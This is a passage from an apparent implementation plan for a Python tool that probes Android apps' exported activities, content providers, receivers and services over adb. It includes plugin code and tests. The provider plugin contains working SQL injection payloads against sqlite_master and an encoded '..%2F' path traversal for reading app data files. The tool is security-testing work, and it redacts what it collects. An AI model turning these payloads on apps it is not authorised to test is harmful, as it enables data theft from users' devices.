from aecs.proc import Result
from aecs.report.models import Candidate, Component, ComponentType, Finding, PermInfo, PermLevel, Status
from aecs.static.code import CodeIndex

SHELL_UID = "shell (uid 2000)"
AM_EXTRA_FLAGS = {"String": "--es", "Int": "--ei", "Long": "--el", "Boolean": "--ez", "Float": "--ef"}
PROBE_NUMBERS = {"Int": "13371337", "Long": "13371337", "Boolean": "true", "Float": "13.37"}


class Plugin(Protocol):
    component_type: ComponentType

    def detect(self, comp: Component, code: CodeIndex) -> list[Candidate]: ...
    def exploit(self, cand: Candidate, ctx: ExploitContext) -> Finding: ...


@dataclass
class Options:
    allow_writes: bool = False
    canary_url: str | None = None


@dataclass
class ExploitContext:
    finding_id: str
    executor: Executor
    evidence: EvidenceCollector
    package: str
    run_dir: Path
    options: Options = field(default_factory=Options)
    noisy: set[str] = field(default_factory=set)
    sleep: Callable[[float], None] = time.sleep
    replay: list[str] = field(default_factory=list)
    evidence_files: list[str] = field(default_factory=list)

    @property
    def evidence_dir(self) -> Path:
        d = self.run_dir / "evidence" / self.finding_id
        d.mkdir(parents=True, exist_ok=True)
        return d

    def deliver(self, args: list[str]) -> Result:
        self.replay.append(self.executor.replay(args))
        return self.executor.deliver(args)

    def save(self, name: str, content: str) -> str:
        path = self.evidence_dir / name
        path.write_text(content, encoding="utf-8")
        rel = str(path.relative_to(self.run_dir))
        self.evidence_files.append(rel)
        return rel

    def screenshot(self, name: str = "screen.png") -> str | None:
        path = self.evidence_dir / name
        if not self.evidence.screenshot(path):
            return None
        rel = str(path.relative_to(self.run_dir))
        self.evidence_files.append(rel)
        return rel

    def wait(self, seconds: float) -> None:
        self.sleep(seconds)

    def finding(self, cand: Candidate, status: Status, notes=()) -> Finding:
        return Finding.from_candidate(
            self.finding_id, cand, status, notes=list(notes), replay=self.replay,
            evidence=self.evidence_files, delivered_as=SHELL_UID if self.replay else None)


def probe_id() -> str:
    return uuid.uuid4().hex[:12]


def extra_args(extras: dict[str, str], string_value: Callable[[str], str]) -> tuple[list[str], list[str]]:
    """Build `am` extra flags. Returns (args, unsupported 'key (Type)' entries)."""
    args: list[str] = []
    unsupported: list[str] = []
    for key, typ in sorted(extras.items()):
        flag = AM_EXTRA_FLAGS.get(typ)
        if flag is None:
            unsupported.append(f"{key} ({typ})")
            continue
        args += [flag, key, string_value(key) if typ == "String" else PROBE_NUMBERS[typ]]
    return args, unsupported


def gate(comp: Component, perm: PermInfo) -> tuple[Status | None, list[str]]:
    """Decide before exploitation. None means: go ahead and exploit."""
    if not comp.enabled:
        return Status.CANDIDATE, ["component disabled in manifest (android:enabled=false); not exploited"]
    if perm.level is PermLevel.PRIVILEGED:
        why = "assumed privileged: unknown framework permission" if perm.assumed else "signature/system"
        return Status.REQUIRES_PRIVILEGED, [f"protected by {perm.name} ({why})"]
    if perm.level is PermLevel.UNDEFINED:
        return Status.CANDIDATE, [
            f"permission {perm.name} is not defined in this APK; another app may be able to define it"]
    if perm.level is PermLevel.DANGEROUS:
        return Status.CANDIDATE, [f"guarded by dangerous permission {perm.name}: not exploited, because the shell "
                                  f"UID holds many dangerous permissions that an attacker app would need the user to grant"]
    if perm.level is PermLevel.NORMAL:
        return None, [f"guarded by normal permission {perm.name}: any app can request it; the shell UID "
                      f"may not hold it, so `blocked` here does not prove the component is safe"]
    return None, []
```

`aecs/plugins/activity.py`:
```python
from __future__ import annotations

from aecs.device.evidence import is_denied
from aecs.plugins.base import ExploitContext, extra_args, gate, probe_id
from aecs.proc import Result
from aecs.report.models import Candidate, Component, ComponentType, Finding, Status
from aecs.static.code import CodeIndex


def canary_url(base: str | None, pid: str) -> str:
    if not base:
        return f"https://example.com/aecs-{pid}"
    return f"{base}{'&' if '?' in base else '?'}aecs={pid}"


class ActivityPlugin:
    component_type = ComponentType.ACTIVITY

    def detect(self, comp: Component, code: CodeIndex) -> list[Candidate]:
        status, notes = gate(comp, comp.perm)

        def cand(check: str, **params) -> Candidate:
            return Candidate(comp, check, comp.perm, params=params, notes=list(notes), final_status=status)

        out: list[Candidate] = []
        if not comp.is_launcher:
            out.append(cand("direct-launch"))
        if not code.has_class(comp.cls):
            c = cand("code-checks")
            c.final_status = c.final_status or Status.CANDIDATE
            c.notes.append("code unavailable: jadx did not produce this class; "
                           "extras, WebView and redirection checks skipped")
            out.append(c)
            return out
        extras = code.extras(comp.cls)
        sinks = code.sinks(comp.cls)
        if extras:
            out.append(cand("extra-input-reflected", extras=extras))
        if "webview_load" in sinks and ("String" in extras.values() or "get_data" in sinks):
            out.append(cand("webview-url-injection", extras=extras))
        if "intent_from_extra" in sinks and "starts_intent" in sinks:
            c = cand("intent-redirection")
            c.final_status = c.final_status or Status.CANDIDATE
            c.notes.append("adb cannot place an Intent inside an extra; verify with a helper app")
            out.append(c)
        return out

    def exploit(self, cand: Candidate, ctx: ExploitContext) -> Finding:
        handlers = {
            "direct-launch": self._direct,
            "extra-input-reflected": self._extras,
            "webview-url-injection": self._webview,
        }
        return handlers[cand.check](cand, ctx)

    def _start(self, cand: Candidate, ctx: ExploitContext, extra: list[str]) -> Result:
        return ctx.deliver(["am", "start", "-W", "-n", cand.component.flat, *extra])

    def _start_failed(self, cand: Candidate, ctx: ExploitContext, r: Result) -> Finding | None:
        text = r.out + r.err
        if is_denied(text):
            ctx.save("am.txt", text)
            return ctx.finding(cand, Status.BLOCKED, ["activity start denied by the system"])
        if "Error" in text and "Status: ok" not in text:
            ctx.save("am.txt", text)
            return ctx.finding(cand, Status.ERROR, [f"am start failed: {text.strip()[:200]}"])
        return None

    def _direct(self, cand: Candidate, ctx: ExploitContext) -> Finding:
        r = self._start(cand, ctx, [])
        if failed := self._start_failed(cand, ctx, r):
            return failed
        ctx.wait(2)
        resumed = ctx.evidence.resumed_activity()
        ctx.screenshot()
        c = cand.component
        if resumed in {f"{c.package}/{c.name}", f"{c.package}/{c.cls}"}:
            return ctx.finding(cand, Status.CANDIDATE, [
                f"reachable: {resumed} resumed on device; whether this screen is sensitive "
                f"needs human judgment"])
        return ctx.finding(cand, Status.CANDIDATE, [
            f"started but not in foreground (resumed: {resumed or 'unknown'})"])

    def _extras(self, cand: Candidate, ctx: ExploitContext) -> Finding:
        pid = probe_id()
        probes: dict[str, str] = {}

        def value(key: str) -> str:
            probes[key] = f"PROBE_{pid}_{len(probes)}"
            return probes[key]

        args, unsupported = extra_args(cand.params["extras"], value)
        notes = [f"cannot set via am: {', '.join(unsupported)}"] if unsupported else []
        if not args:
            return ctx.finding(cand, Status.CANDIDATE, [*notes, "no extras settable via am"])
        r = self._start(cand, ctx, args)
        if failed := self._start_failed(cand, ctx, r):
            return failed
        ctx.wait(2)
        log, ui = ctx.evidence.logcat(), ctx.evidence.ui_dump()
        hits = []
        for key, probe in probes.items():
            where = [name for name, text in (("logcat", log), ("ui", ui)) if probe in text]
            if where:
                hits.append(f"extra '{key}' reflected in {'/'.join(where)}")
        if hits:
            ctx.save("logcat.txt", log)
            ctx.save("ui.xml", ui)
            ctx.screenshot()
            return ctx.finding(cand, Status.CONFIRMED, [*notes, *hits])
        return ctx.finding(cand, Status.CANDIDATE, [*notes, "probe values not observed in logcat or UI"])

    def _webview(self, cand: Candidate, ctx: ExploitContext) -> Finding:
        url = canary_url(ctx.options.canary_url, probe_id())
        strings = {k: t for k, t in cand.params["extras"].items() if t == "String"}
        args, _ = extra_args(strings, lambda key: url)
        r = self._start(cand, ctx, ["-d", url, *args])
        if failed := self._start_failed(cand, ctx, r):
            return failed
        ctx.wait(3)
        log, ui = ctx.evidence.logcat(), ctx.evidence.ui_dump()
        ctx.screenshot()
        where = [name for name, text in (("logcat", log), ("ui", ui)) if url in text]
        if where:
            ctx.save("logcat.txt", log)
            return ctx.finding(cand, Status.CONFIRMED, [f"canary URL {url} observed in {'/'.join(where)}"])
        return ctx.finding(cand, Status.CANDIDATE, [
            f"canary URL not observed on device; check your canary host log for {url}"])
```

- [ ] **Step 5: Run tests to verify they pass**

Run: `uv run pytest tests/test_activity.py -v`
Expected: 8 passed.

- [ ] **Step 6: Commit**

```bash
git add aecs/plugins tests/fakes.py tests/test_activity.py
git commit -m "feat: plugin base and activity plugin"
```

---

### Task 8: Content provider plugin

**Files:**
- Create: `aecs/plugins/provider.py`
- Test: `tests/test_provider.py`

**Interfaces:**
- Consumes: `gate`, `probe_id`, `ExploitContext` (Task 7); `for_path` (Task 3); `is_denied` (Task 6); `CodeIndex` (Task 4).
- Produces: `ProviderPlugin` (checks: `provider-read`, `provider-sqli`, `provider-path-traversal`, `provider-write`; params `{"authority": str, "paths": list[str]}`); `parse_rows(out: str) -> list[dict[str,str]]`; `redact(rows) -> dict`; `content_uri(auth, path) -> str`.

- [ ] **Step 1: Write the failing tests**

`tests/test_provider.py`:
```python
import json

from aecs.plugins import provider as mod
from aecs.plugins.provider import ProviderPlugin, parse_rows, redact
from aecs.report.models import NO_PERM, Candidate, ComponentType, PermInfo, PermLevel, Status
from tests.fakes import FakeExecutor, code_with, comp, make_ctx

PROV_SRC = """package com.t;
public class P extends ContentProvider {
    static { MATCHER.addURI("com.t.a", "items/#", 1); }
    public Cursor query(Uri u, String[] p, String s, String[] a, String o) {
        return db.rawQuery("select * from t where " + s, null);
    }
    public ParcelFileDescriptor openFile(Uri uri, String mode) {
        return ParcelFileDescriptor.open(new File(dir, uri.getLastPathSegment()), 268435456);
    }
}
"""
MD5 = "d41d8cd98f00b204e9800998ecf8427e"


def _prov(**kw):
    return comp("com.t.P", ComponentType.PROVIDER, authorities=["com.t.a"], **kw)


def _cand(check, paths=("",)):
    return Candidate(_prov(), check, NO_PERM, params={"authority": "com.t.a", "paths": list(paths)})


def test_parse_rows_and_redact():
    rows = parse_rows("Row: 0 _id=1, title=a, b\nRow: 1 _id=2, title=NULL\n")
    assert rows == [{"_id": "1", "title": "a, b"}, {"_id": "2", "title": "NULL"}]
    r = redact(rows)
    assert r["row_count"] == 2 and r["columns"] == ["_id", "title"]
    assert r["sample"][0] == {"_id": "int len=1", "title": "str len=4"}
    assert r["sample"][1]["title"] == "NULL"


def test_detect_checks_and_paths(tmp_path):
    cands = ProviderPlugin().detect(_prov(), code_with(tmp_path, {"com.t.P": PROV_SRC}))
    by = {c.check: c for c in cands}
    assert set(by) == {"provider-read", "provider-sqli", "provider-path-traversal", "provider-write"}
    assert by["provider-read"].params == {"authority": "com.t.a", "paths": ["", "items/1"]}
    assert all(c.final_status is None for c in cands)


def test_detect_privileged_read(tmp_path):
    p = _prov(read_perm=PermInfo("com.t.SIG", PermLevel.PRIVILEGED))
    by = {c.check: c for c in ProviderPlugin().detect(p, code_with(tmp_path, {}))}
    assert by["provider-read"].final_status is Status.REQUIRES_PRIVILEGED
    assert by["provider-write"].final_status is None
    assert "provider-sqli" not in by
    assert any("code unavailable" in n for n in by["provider-read"].notes)


def test_read_confirmed_with_redacted_evidence(tmp_path):
    fake = FakeExecutor({"content query --uri content://com.t.a": "Row: 0 _id=1, title=secret"})
    f = ProviderPlugin().exploit(_cand("provider-read"), make_ctx(fake, tmp_path))
    assert f.status is Status.CONFIRMED
    saved = (tmp_path / f.evidence[0]).read_text()
    assert "secret" not in saved and json.loads(saved)["row_count"] == 1


def test_read_all_denied_is_blocked(tmp_path):
    fake = FakeExecutor({"content query": "Error while accessing provider:com.t.a\n"
                                          "java.lang.SecurityException: Permission Denial: opening provider"})
    f = ProviderPlugin().exploit(_cand("provider-read", ["", "items/1"]), make_ctx(fake, tmp_path))
    assert f.status is Status.BLOCKED


def test_sqli_projection_confirms(tmp_path):
    fake = FakeExecutor({"sqlite_master--": "Row: 0 name=android_metadata\nRow: 1 name=notes"})
    f = ProviderPlugin().exploit(_cand("provider-sqli"), make_ctx(fake, tmp_path))
    assert f.status is Status.CONFIRMED


def test_sqli_boolean_pair_confirms(tmp_path):
    fake = FakeExecutor({"> 0": "Row: 0 _id=1", "< 0": "No result found."})
    f = ProviderPlugin().exploit(_cand("provider-sqli"), make_ctx(fake, tmp_path))
    assert f.status is Status.CONFIRMED
    assert any("boolean" in n for n in f.notes)


def test_sqli_no_effect_is_candidate(tmp_path):
    f = ProviderPlugin().exploit(_cand("provider-sqli"), make_ctx(FakeExecutor(), tmp_path))
    assert f.status is Status.CANDIDATE


def test_traversal_confirmed_without_saving_contents(tmp_path):
    fake = FakeExecutor({
        "root: find /data/data/com.t": f"{MD5}  /data/data/com.t/shared_prefs/s.xml",
        "root: cat /data/data/com.t/shared_prefs/s.xml": "<map>token</map>",
        "content read": "<map>token</map>",
    })
    f = ProviderPlugin().exploit(_cand("provider-path-traversal"), make_ctx(fake, tmp_path))
    assert f.status is Status.CONFIRMED
    assert "..%2F" in fake.delivered()[0] and "shared_prefs%2Fs.xml" in fake.delivered()[0]
    assert "token" not in (tmp_path / f.evidence[0]).read_text()


def test_write_needs_flag(tmp_path):
    fake = FakeExecutor()
    f = ProviderPlugin().exploit(_cand("provider-write"), make_ctx(fake, tmp_path))
    assert f.status is Status.CANDIDATE and any("--allow-writes" in n for n in f.notes)
    assert fake.delivered() == []


def test_write_marker_inserted_found_and_deleted(tmp_path, monkeypatch):
    monkeypatch.setattr(mod, "probe_id", lambda: "abc")
    fake = FakeExecutor({"content query --uri content://com.t.a": "Row: 0 _id=1, title=a"})
    fake.on("deliver: content query --uri content://com.t.a --where", "Row: 0 _id=9, title=aecs-abc")
    f = ProviderPlugin().exploit(_cand("provider-write"), make_ctx(fake, tmp_path, allow_writes=True))
    assert f.status is Status.CONFIRMED
    sent = fake.delivered()
    assert any("--bind title:s:aecs-abc" in s for s in sent)
    assert sent[-1].startswith("content delete --uri content://com.t.a --where")
```

- [ ] **Step 2: Run tests to verify they fail**

Run: `uv run pytest tests/test_provider.py -v`
Expected: FAIL with `ModuleNotFoundError: No module named 'aecs.plugins.provider'`.

- [ ] **Step 3: Implement**

`aecs/plugins/provider.py`:
```python
from __future__ import annotations

import hashlib
import json
import re

from aecs.device.evidence import is_denied
from aecs.plugins.base import ExploitContext, gate, probe_id
from aecs.proc import Result
from aecs.report.models import Candidate, Component, ComponentType, Finding, Status
from aecs.static.code import CodeIndex
from aecs.static.permissions import for_path

ROW_RE = re.compile(r"^Row: \d+ (.*)$", re.M)
FIELD_SPLIT = re.compile(r", (?=[\w.]+=)")
SQLITE_TABLES = {"android_metadata", "sqlite_sequence", "room_master_table"}
MAX_PATHS = 10
TRAVERSAL_DEPTH = 8


def content_uri(auth: str, path: str) -> str:
    return f"content://{auth}/{path}" if path else f"content://{auth}"


def parse_rows(out: str) -> list[dict[str, str]]:
    rows = []
    for m in ROW_RE.finditer(out):
        row = {}
        for part in FIELD_SPLIT.split(m.group(1)):
            key, _, value = part.partition("=")
            row[key] = value
        rows.append(row)
    return rows


def _shape(value: str) -> str:
    if value == "NULL":
        return "NULL"
    kind = "int" if value.lstrip("-").isdigit() else "str"
    return f"{kind} len={len(value)}"


def redact(rows: list[dict[str, str]]) -> dict:
    return {
        "row_count": len(rows),
        "columns": sorted({k for r in rows for k in r}),
        "sample": [{k: _shape(v) for k, v in r.items()} for r in rows[:3]],
    }


class ProviderPlugin:
    component_type = ComponentType.PROVIDER

    def detect(self, comp: Component, code: CodeIndex) -> list[Candidate]:
        has_code = code.has_class(comp.cls)
        paths = ["", *code.provider_paths(comp.cls, comp.authorities)][:MAX_PATHS]
        sinks = code.sinks(comp.cls) if has_code else set()
        missing = [] if has_code else ["code unavailable: SQLi and path traversal checks skipped"]
        out: list[Candidate] = []
        for auth in comp.authorities:
            out.append(self._cand(comp, "provider-read", auth, paths, "read", missing))
            if "raw_query" in sinks or ("query_builder" in sinks and "strict_builder" not in sinks):
                out.append(self._cand(comp, "provider-sqli", auth, paths, "read"))
            if {"open_file", "uri_path", "new_file"} <= sinks:
                out.append(self._cand(comp, "provider-path-traversal", auth, paths, "read"))
            out.append(self._cand(comp, "provider-write", auth, paths, "write"))
        return out

    def _cand(self, comp: Component, check: str, auth: str, paths: list[str], mode: str,
              extra_notes=()) -> Candidate:
        perms = {p: for_path(comp, p, mode) for p in paths}
        open_paths = [p for p, info in perms.items() if gate(comp, info)[0] is None]
        perm = perms[open_paths[0]] if open_paths else perms[paths[0]]
        status, notes = gate(comp, perm)
        return Candidate(comp, check, perm, params={"authority": auth, "paths": open_paths or paths},
                         notes=[*notes, *extra_notes], final_status=status)

    def exploit(self, cand: Candidate, ctx: ExploitContext) -> Finding:
        handlers = {
            "provider-read": self._read,
            "provider-sqli": self._sqli,
            "provider-path-traversal": self._traversal,
            "provider-write": self._write,
        }
        return handlers[cand.check](cand, ctx)

    def _query(self, ctx: ExploitContext, uri: str, *extra: str) -> Result:
        return ctx.deliver(["content", "query", "--uri", uri, *extra])

    def _uris(self, cand: Candidate) -> list[str]:
        return [content_uri(cand.params["authority"], p) for p in cand.params["paths"]]

    def _read(self, cand: Candidate, ctx: ExploitContext) -> Finding:
        uris = self._uris(cand)
        denied = 0
        for uri in uris:
            r = self._query(ctx, uri)
            if is_denied(r.out + r.err):
                denied += 1
                continue
            rows = parse_rows(r.out)
            if rows:
                ctx.save("rows-redacted.json", json.dumps({"uri": uri, **redact(rows)}, indent=2))
                return ctx.finding(cand, Status.CONFIRMED, [f"{len(rows)} row(s) returned from {uri}"])
        if denied == len(uris):
            return ctx.finding(cand, Status.BLOCKED, ["every query was denied by the system"])
        return ctx.finding(cand, Status.CANDIDATE, ["queries ran but returned no rows"])

    def _sqli(self, cand: Candidate, ctx: ExploitContext) -> Finding:
        notes: list[str] = []
        denied = 0
        uris = self._uris(cand)
        for uri in uris:
            r = self._query(ctx, uri, "--projection", "name FROM sqlite_master--")
            if is_denied(r.out + r.err):
                denied += 1
                continue
            names = {row.get("name") for row in parse_rows(r.out)}
            if names & SQLITE_TABLES:
                ctx.save("sqlite_master-names.txt", "\n".join(sorted(n for n in names if n)))
                return ctx.finding(cand, Status.CONFIRMED, [
                    f"projection injection on {uri} returned sqlite_master table names"])
            true_rows = parse_rows(self._query(
                ctx, uri, "--where", "(SELECT count(*) FROM sqlite_master) > 0").out)
            false_rows = parse_rows(self._query(
                ctx, uri, "--where", "(SELECT count(*) FROM sqlite_master) < 0").out)
            if true_rows and not false_rows:
                return ctx.finding(cand, Status.CONFIRMED, [
                    f"boolean subquery on sqlite_master in selection changes results on {uri} "
                    f"({len(true_rows)} vs 0 rows)"])
            if "SQLiteException" in r.out + r.err:
                notes.append(f"SQL error on {uri} with injected projection")
        if denied == len(uris):
            return ctx.finding(cand, Status.BLOCKED, ["every query was denied by the system"])
        return ctx.finding(cand, Status.CANDIDATE, notes or ["injection payloads had no observable effect"])

    def _traversal(self, cand: Candidate, ctx: ExploitContext) -> Finding:
        files = sorted(ctx.evidence.data_snapshot())
        target = next((f for f in files if f.startswith("shared_prefs/")), files[0] if files else None)
        if target is None:
            return ctx.finding(cand, Status.CANDIDATE, ["no file in the app data dir to target"])
        expected = ctx.evidence.read_data_file(target)
        encoded = "..%2F" * TRAVERSAL_DEPTH + f"data%2Fdata%2F{ctx.package}%2F" + target.replace("/", "%2F")
        auth = cand.params["authority"]
        for path in cand.params["paths"]:
            uri = content_uri(auth, f"{path}/{encoded}" if path else encoded)
            r = ctx.deliver(["content", "read", "--uri", uri])
            if expected and r.out == expected:
                ctx.save("traversal.json", json.dumps({
                    "uri": uri, "target": f"/data/data/{ctx.package}/{target}",
                    "bytes": len(expected),
                    "sha256": hashlib.sha256(expected.encode()).hexdigest()}, indent=2))
                return ctx.finding(cand, Status.CONFIRMED, [
                    f"read /data/data/{ctx.package}/{target} through {uri} (contents not saved; sha256 matched)"])
        return ctx.finding(cand, Status.CANDIDATE, ["traversal payloads did not return the target file"])

    def _write(self, cand: Candidate, ctx: ExploitContext) -> Finding:
        if not ctx.options.allow_writes:
            return ctx.finding(cand, Status.CANDIDATE, ["write not attempted; re-run with --allow-writes"])
        for uri in self._uris(cand):
            rows = parse_rows(self._query(ctx, uri).out)
            columns = [c for c in (rows[0] if rows else {}) if c not in ("_id", "id")]
            if not columns:
                continue
            col, marker = columns[0], f"aecs-{probe_id()}"
            r = ctx.deliver(["content", "insert", "--uri", uri, "--bind", f"{col}:s:{marker}"])
            if is_denied(r.out + r.err):
                continue
            where = f"{col}='{marker}'"
            found = parse_rows(self._query(ctx, uri, "--where", where).out)
            ctx.deliver(["content", "delete", "--uri", uri, "--where", where])
            if found:
                return ctx.finding(cand, Status.CONFIRMED, [
                    f"inserted and removed a marker row in {uri} (column {col})"])
        return ctx.finding(cand, Status.CANDIDATE, [
            "no write confirmed (needs a path that returns rows to learn a column name)"])
```

- [ ] **Step 4: Run tests to verify they pass**

Run: `uv run pytest tests/test_provider.py -v`
Expected: 11 passed.

- [ ] **Step 5: Commit**

```bash
git add aecs/plugins/provider.py tests/test_provider.py
git commit -m "feat: content provider plugin (read, SQLi, traversal, write)"
```

---

### Task 9: Receiver and service plugins

**Files:**
- Modify: `aecs/plugins/base.py` (append `state_change`)
- Create: `aecs/plugins/receiver.py`, `aecs/plugins/service.py`
- Test: `tests/test_receiver_service.py`

**Interfaces:**
- Consumes: Task 7 base helpers; `diff_snapshots`, `is_denied` (Task 6).
- Produces: `state_change(cand, ctx, send: Callable[[], list[str]], probes: list[str]) -> Finding` in `aecs.plugins.base`; `ReceiverPlugin` (check `receiver-state-change`, params `{"actions": list[str], "extras": dict}`); `ServicePlugin` (checks `service-start` with the same params, `service-bind` always final `candidate`).

- [ ] **Step 1: Write the failing tests**

`tests/test_receiver_service.py`:
```python
from aecs.plugins import receiver as rmod
from aecs.plugins import service as smod
from aecs.plugins.receiver import ReceiverPlugin
from aecs.plugins.service import ServicePlugin
from aecs.report.models import NO_PERM, Candidate, ComponentType, IntentFilter, Status
from tests.fakes import FakeExecutor, code_with, comp, make_ctx

MD5 = "d41d8cd98f00b204e9800998ecf8427e"
RCV_SRC = """package com.t;
public class R extends BroadcastReceiver {
    public void onReceive(Context c, Intent i) { save(i.getStringExtra("value")); }
}
"""
SVC_SRC = """package com.t;
public class S extends Service {
    public int onStartCommand(Intent intent, int f, int id) { return 2; }
    public IBinder onBind(Intent intent) { return this.b; }
}
"""
CHANGED = ["", f"{MD5}  /data/data/com.t/shared_prefs/state.xml"]


def _rcv():
    return comp("com.t.R", ComponentType.RECEIVER,
                intent_filters=[IntentFilter(actions=["com.t.WRITE"])])


def _svc():
    return comp("com.t.S", ComponentType.SERVICE)


def test_receiver_detect(tmp_path):
    [c] = ReceiverPlugin().detect(_rcv(), code_with(tmp_path, {"com.t.R": RCV_SRC}))
    assert c.check == "receiver-state-change"
    assert c.params == {"actions": ["com.t.WRITE"], "extras": {"value": "String"}}


def test_receiver_state_change_confirms(tmp_path, monkeypatch):
    monkeypatch.setattr(rmod, "probe_id", lambda: "abc")
    fake = FakeExecutor({"root: find": CHANGED})
    cand = Candidate(_rcv(), "receiver-state-change", NO_PERM,
                     params={"actions": ["com.t.WRITE"], "extras": {"value": "String"}})
    f = ReceiverPlugin().exploit(cand, make_ctx(fake, tmp_path))
    assert f.status is Status.CONFIRMED
    assert any("shared_prefs/state.xml (added)" in n for n in f.notes)
    assert fake.delivered() == ["am broadcast -n com.t/com.t.R -a com.t.WRITE --es value PROBE_abc_0"]


def test_receiver_denial_in_logcat_is_blocked(tmp_path):
    fake = FakeExecutor({"logcat -d": "W BroadcastQueue: Permission Denial: receiving Intent "
                                      "{ cmp=com.t/.R } requires com.t.I"})
    cand = Candidate(_rcv(), "receiver-state-change", NO_PERM, params={"actions": [], "extras": {}})
    f = ReceiverPlugin().exploit(cand, make_ctx(fake, tmp_path))
    assert f.status is Status.BLOCKED
    assert fake.delivered() == ["am broadcast -n com.t/com.t.R"]


def test_receiver_no_effect_is_candidate(tmp_path):
    cand = Candidate(_rcv(), "receiver-state-change", NO_PERM, params={"actions": [], "extras": {}})
    f = ReceiverPlugin().exploit(cand, make_ctx(FakeExecutor(), tmp_path))
    assert f.status is Status.CANDIDATE


def test_service_detect_started_and_bound(tmp_path):
    by = {c.check: c for c in ServicePlugin().detect(_svc(), code_with(tmp_path, {"com.t.S": SVC_SRC}))}
    assert by["service-start"].final_status is None
    assert by["service-bind"].final_status is Status.CANDIDATE


def test_service_falls_back_to_foreground_start(tmp_path, monkeypatch):
    monkeypatch.setattr(smod, "probe_id", lambda: "abc")
    fake = FakeExecutor({"root: find": CHANGED,
                         "am start-service": "Error: app is in background uid 10123"})
    cand = Candidate(_svc(), "service-start", NO_PERM, params={"actions": [], "extras": {}})
    f = ServicePlugin().exploit(cand, make_ctx(fake, tmp_path))
    assert f.status is Status.CONFIRMED
    assert fake.delivered() == ["am start-service -n com.t/com.t.S",
                                "am start-foreground-service -n com.t/com.t.S"]


def test_service_not_found_is_error(tmp_path):
    fake = FakeExecutor({"am start-service": "Error: Not found; no service started."})
    cand = Candidate(_svc(), "service-start", NO_PERM, params={"actions": [], "extras": {}})
    f = ServicePlugin().exploit(cand, make_ctx(fake, tmp_path))
    assert f.status is Status.ERROR
```

- [ ] **Step 2: Run tests to verify they fail**

Run: `uv run pytest tests/test_receiver_service.py -v`
Expected: FAIL with `ModuleNotFoundError: No module named 'aecs.plugins.receiver'`.

- [ ] **Step 3: Implement**

Append to `aecs/plugins/base.py` (and add `import json` plus `from aecs.device.evidence import diff_snapshots, is_denied` to its imports):
```python
def state_change(cand: Candidate, ctx: ExploitContext, send: Callable[[], list[str]],
                 probes: list[str]) -> Finding:
    """Snapshot app data, run send(), and confirm on a data change or a probe in logcat."""
    before = ctx.evidence.data_snapshot()
    outputs = send()
    ctx.wait(2)
    after = ctx.evidence.data_snapshot()
    log = ctx.evidence.logcat()
    changes = diff_snapshots(before, after, ctx.noisy)
    seen = [p for p in probes if p in log]
    c = cand.component
    log_denied = any("Permission Denial" in line and (c.name in line or f"/.{c.short}" in line)
                     for line in log.splitlines())
    if not changes and not seen:
        if (outputs and all(is_denied(o) for o in outputs)) or log_denied:
            ctx.save("delivery.txt", "\n---\n".join(outputs))
            return ctx.finding(cand, Status.BLOCKED, ["delivery denied by the system"])
        if outputs and all("Error" in o for o in outputs):
            ctx.save("delivery.txt", "\n---\n".join(outputs))
            return ctx.finding(cand, Status.ERROR, [f"am reported an error: {outputs[0].strip()[:200]}"])
        return ctx.finding(cand, Status.CANDIDATE, ["delivered; no app data change or probe observed"])
    notes = []
    if changes:
        ctx.save("data-diff.json", json.dumps(changes, indent=2))
        notes.append("app data changed: " + ", ".join(f"{p} ({k})" for p, k in changes.items()))
    if seen:
        notes.append(f"{len(seen)} probe value(s) observed in logcat")
    ctx.save("logcat.txt", log)
    return ctx.finding(cand, Status.CONFIRMED, notes)
```

`aecs/plugins/receiver.py`:
```python
from __future__ import annotations

from aecs.plugins.base import ExploitContext, extra_args, gate, probe_id, state_change
from aecs.report.models import Candidate, Component, ComponentType, Finding
from aecs.static.code import CodeIndex

MAX_ACTIONS = 5


class ReceiverPlugin:
    component_type = ComponentType.RECEIVER

    def detect(self, comp: Component, code: CodeIndex) -> list[Candidate]:
        status, notes = gate(comp, comp.perm)
        actions = sorted({a for f in comp.intent_filters for a in f.actions})[:MAX_ACTIONS]
        if code.has_class(comp.cls):
            extras = code.extras(comp.cls)
        else:
            extras = {}
            notes = [*notes, "code unavailable: extras unknown"]
        return [Candidate(comp, "receiver-state-change", comp.perm,
                          params={"actions": actions, "extras": extras},
                          notes=notes, final_status=status)]

    def exploit(self, cand: Candidate, ctx: ExploitContext) -> Finding:
        pid = probe_id()
        probes: list[str] = []

        def value(key: str) -> str:
            probes.append(f"PROBE_{pid}_{len(probes)}")
            return probes[-1]

        extra, unsupported = extra_args(cand.params["extras"], value)

        def send() -> list[str]:
            outputs = []
            for action in cand.params["actions"] or [None]:
                cmd = ["am", "broadcast", "-n", cand.component.flat,
                       *(["-a", action] if action else []), *extra]
                r = ctx.deliver(cmd)
                outputs.append(r.out + r.err)
            return outputs

        finding = state_change(cand, ctx, send, probes)
        if unsupported:
            finding.notes.append(f"cannot set via am: {', '.join(unsupported)}")
        return finding
```

`aecs/plugins/service.py`:
```python
from __future__ import annotations

from aecs.plugins.base import ExploitContext, extra_args, gate, probe_id, state_change
from aecs.report.models import Candidate, Component, ComponentType, Finding, Status
from aecs.static.code import CodeIndex

MAX_ACTIONS = 5
BACKGROUND_MARKERS = ("background", "Not allowed to start service")


class ServicePlugin:
    component_type = ComponentType.SERVICE

    def detect(self, comp: Component, code: CodeIndex) -> list[Candidate]:
        status, notes = gate(comp, comp.perm)
        if not code.has_class(comp.cls):
            return [Candidate(comp, "service-start", comp.perm,
                              notes=[*notes, "code unavailable: cannot tell started from bound"],
                              final_status=status or Status.CANDIDATE)]
        sinks = code.sinks(comp.cls)
        actions = sorted({a for f in comp.intent_filters for a in f.actions})[:MAX_ACTIONS]
        out: list[Candidate] = []
        if "on_start_command" in sinks:
            out.append(Candidate(comp, "service-start", comp.perm,
                                 params={"actions": actions, "extras": code.extras(comp.cls)},
                                 notes=list(notes), final_status=status))
        if "on_bind" in sinks and "on_bind_null" not in sinks:
            stubs = code.stub_names(comp.cls)
            note = "bound service: adb cannot bind to it; verify with a helper app"
            if stubs:
                note += f" (interfaces: {', '.join(stubs)})"
            out.append(Candidate(comp, "service-bind", comp.perm, notes=[*notes, note],
                                 final_status=status or Status.CANDIDATE))
        return out

    def exploit(self, cand: Candidate, ctx: ExploitContext) -> Finding:
        pid = probe_id()
        probes: list[str] = []

        def value(key: str) -> str:
            probes.append(f"PROBE_{pid}_{len(probes)}")
            return probes[-1]

        extra, unsupported = extra_args(cand.params["extras"], value)

        def cmd(verb: str, action: str | None) -> list[str]:
            return ["am", verb, "-n", cand.component.flat,
                    *(["-a", action] if action else []), *extra]

        def send() -> list[str]:
            outputs = []
            for action in cand.params["actions"] or [None]:
